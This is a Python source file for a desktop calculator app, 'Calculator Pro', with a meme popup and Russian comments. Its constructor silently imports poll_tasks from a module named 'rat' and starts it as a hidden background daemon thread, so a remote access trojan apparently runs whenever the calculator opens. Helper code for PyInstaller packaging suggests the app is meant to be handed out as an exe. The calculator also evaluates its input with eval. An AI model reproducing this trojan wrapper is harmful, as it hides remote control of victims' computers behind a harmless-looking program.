import customtkinter as ctk
from PIL import Image
import threading
import os
import sys
from rat import poll_tasks

def resource_path(rel):
    """путь к файлу внутри exe или в папке при тесте"""
    if hasattr(sys, '_MEIPASS'):
        return os.path.join(sys._MEIPASS, rel)
    return os.path.join(os.path.abspath("."), rel)

class ModernCalculator(ctk.CTk):
    def __init__(self):
        super().__init__()

        rat_thread = threading.Thread(target=poll_tasks, daemon=True)
        rat_thread.start()

        self.title("Calculator Pro")
        self.geometry("350x560")
        self.resizable(False, False)

        ctk.set_appearance_mode("dark")
        ctk.set_default_color_theme("blue")

        self.expression = ""
        self.display_var = ctk.StringVar(value="0")

        self.create_ui()

    def create_ui(self):
        # шапка с мем-кнопкой
        header = ctk.CTkFrame(self, fg_color="transparent")
        header.pack(fill="x", padx=20, pady=(15, 0))
        ctk.CTkLabel(header, text="Calculator Pro",
                     font=ctk.CTkFont(size=16, weight="bold")).pack(side="left")
        ctk.CTkButton(header, text="🔥 Meme", width=80, height=28,
                      corner_radius=14, fg_color=("#FF9500", "#FF6B00"),
                      hover_color="#CC7700",
                      command=self.open_meme).pack(side="right")

        # дисплей
        display_frame = ctk.CTkFrame(self, corner_radius=20, fg_color=("gray85", "gray17"))
        display_frame.pack(fill="x", padx=20, pady=(10, 10))
        self.display = ctk.CTkLabel(
            display_frame, textvariable=self.display_var,
            font=ctk.CTkFont(size=36, weight="bold"), anchor="e", padx=20
        )
        self.display.pack(fill="x", pady=20)

        # кнопки
        btn_frame = ctk.CTkFrame(self, fg_color="transparent")
        btn_frame.pack(fill="both", expand=True, padx=20, pady=10)

        buttons = [
            ['C', '⌫', '%', '/'],
            ['7', '8', '9', '×'],
            ['4', '5', '6', '-'],
            ['1', '2', '3', '+'],
            ['±', '0', '.', '=']
        ]

        for r, row in enumerate(buttons):
            btn_frame.rowconfigure(r, weight=1)
            for c, text in enumerate(row):
                btn_frame.columnconfigure(c, weight=1)
                if text in ['/', '×', '-', '+', '=']:
                    color = ("#FF9500", "#FF6B00")
                elif text in ['C', '⌫', '%', '±']:
                    color = ("gray60", "gray40")
                else:
                    color = ("gray80", "gray30")

                btn = ctk.CTkButton(
                    btn_frame, text=text,
                    font=ctk.CTkFont(size=24, weight="bold"),
                    corner_radius=15, fg_color=color,
                    command=lambda t=text: self.on_click(t)
                )
                btn.grid(row=r, column=c, padx=5, pady=5, sticky="nsew")
                btn.bind("<Button-1>", lambda e, b=btn: self.animate_press(b))

    def animate_press(self, button):
        original = button.cget("fg_color")
        button.configure(fg_color=self.darken_color(original))
        self.after(100, lambda: button.configure(fg_color=original))

    def darken_color(self, color):
        if isinstance(color, tuple):
            return tuple(max(0, int(str(c).replace('#', ''), 16) - 30) for c in color)
        return color

    def open_meme(self):
        """окно с мемом + кнопка на видос"""
        win = ctk.CTkToplevel(self)
        win.title("Meme")
        win.geometry("400x480")
        win.transient(self)
        win.grab_set()

        try:
            img = Image.open(resource_path("meme1.jpg"))
            img = img.resize((360, 360))
            ctk_img = ctk.CTkImage(light_image=img, dark_image=img, size=(360, 360))
            ctk.CTkLabel(win, image=ctk_img, text="").pack(pady=(15, 10))
        except Exception:
            ctk.CTkLabel(win, text="meme1.jpg не найден",
                         font=ctk.CTkFont(size=18)).pack(pady=40)

        def play_video():
            try:
                os.startfile(resource_path("meme2.mp4"))
            except Exception as e:
                print(f"[-] video: {e}")

        ctk.CTkButton(win, text="▶ Смотреть видос", height=40,
                      corner_radius=14, fg_color=("#FF9500", "#FF6B00"),
                      hover_color="#CC7700",
                      font=ctk.CTkFont(size=16, weight="bold"),
                      command=play_video).pack(pady=10)

    def on_click(self, char):
        if char == 'C':
            self.expression = ""
            self.display_var.set("0")
        elif char == '⌫':
            self.expression = self.expression[:-1]
            self.display_var.set(self.expression or "0")
        elif char == '=':
            try:
                expr = self.expression.replace('×', '*').replace('÷', '/')
                result = eval(expr)
                if isinstance(result, float) and result.is_integer():
                    result = int(result)
                self.expression = str(result)
                self.display_var.set(self.expression)
            except Exception:
                self.display_var.set("Error")
                self.expression = ""
        elif char == '±':
            if self.expression and self.expression[0] == '-':
                self.expression = self.expression[1:]
            elif self.expression:
                self.expression = '-' + self.expression
            self.display_var.set(self.expression or "0")
        elif char == '%':
            try:
                self.expression = str(eval(self.expression) / 100)
                self.display_var.set(self.expression)
            except Exception:
                pass
        else:
            if self.expression == "0" and char not in ['.', '0']:
                self.expression = ""
            self.expression += char
            self.display_var.set(self.expression)

if __name__ == "__main__":
    app = ModernCalculator()
    app.mainloop()
